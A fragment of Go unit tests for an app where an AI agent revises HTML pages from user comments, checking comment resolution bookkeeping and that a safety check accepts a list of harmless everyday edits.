	ans, _ := json.Marshal(reviseOut{Edits: []Edit{{"Old", "New"}}, Resolves: []string{c1, c1, c2},
		Skipped: []reviseSkip{{c1, "x"}, {c3, "y"}, {c3, "y"}, {"zz", "y"}}})
	reviseAnswer(t, rec, string(ans))
	do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...)
	if r := do(app, "DELETE", "/api/artifacts/"+m.ID+"/comments/"+c2, "", page...); r.Code != 200 { // while claude works
		t.Fatalf("delete: %d %s", r.Code, r.Body)
	}
	if st := reviseWait(t, a, m.ID); st.Resolved != 1 || len(st.Skipped) != 1 || st.Skipped[0].ID != c3 {
		t.Errorf("one resolved (once, the deleted one not), one skipped (once, not one it resolved): %+v", st)
	}
}

// Everyday edits of a page with a script (most made by an agent have one) pass
func TestReviseSafeEveryday(t *testing.T) {
	page := `<!doctype html><html><head><title>Q3 Plan</title><style>body{font-family:system-ui}</style></head><body>
<h1>Q3 Plan</h1><p class="lead">Updated: 2026-12-01</p>
<h2>Step 1: Install</h2><p>Run the installer and wait.</p>
<h2>Schedule</h2><ul><li>Kickoff at 10:30</li><li>Review at 15:00</li></ul>
<p>See https://example.org/docs for details.</p>
<table><tr><th>Metric</th><th>Value</th></tr><tr><td>Users</td><td>1,200</td></tr><tr><td>Growth</td><td>a &gt; b</td></tr></table>
<input placeholder="e.g. 10:00"><button id="go">Calculate</button><p id="out"></p>
<script>document.getElementById("go").onclick=()=>{document.getElementById("out").textContent="42"}</script>
</body></html>`
	edits := [][2]string{
		{"Run the installer and wait.", "Run the installer, then wait a minute."},
		{"Step 1: Install", "Step 1: Setup"},
		{"Kickoff at 10:30", "Kickoff at 11:00"},
		{"Review at 15:00", "Review at 16:00"},
		{"See https://example.org/docs for details.", "See https://example.org/docs for more details."},
		{"<td>1,200</td>", "<td>1,350</td>"},
		{"a &gt; b", "a &gt; c"},
		{`placeholder="e.g. 10:00"`, `placeholder="e.g. 09:00"`},
		{"Updated: 2026-12-01", "Updated: 2026-12-10"},
		{"<h1>Q3 Plan</h1>", "<h1>Q3 Plan (draft)</h1>"},
		{"Calculate", "Compute"},
		{"body{font-family:system-ui}", "body{font-family:system-ui;color:#333}"},
		{"<h2>Schedule</h2>", "<h2>Schedule</h2><p>Times are JST.</p>"},
		{"<h2>Schedule</h2>", "<h2>Schedule</h2><p>Note: times are JST.</p>"},
	}
	for _, e := range edits {
		if err := reviseSafe("index.html", page, strings.Replace(page, e[0], e[1], 1), ""); err != nil {
			t.Errorf("%q: %v", e[1], err)
		}
	}
}
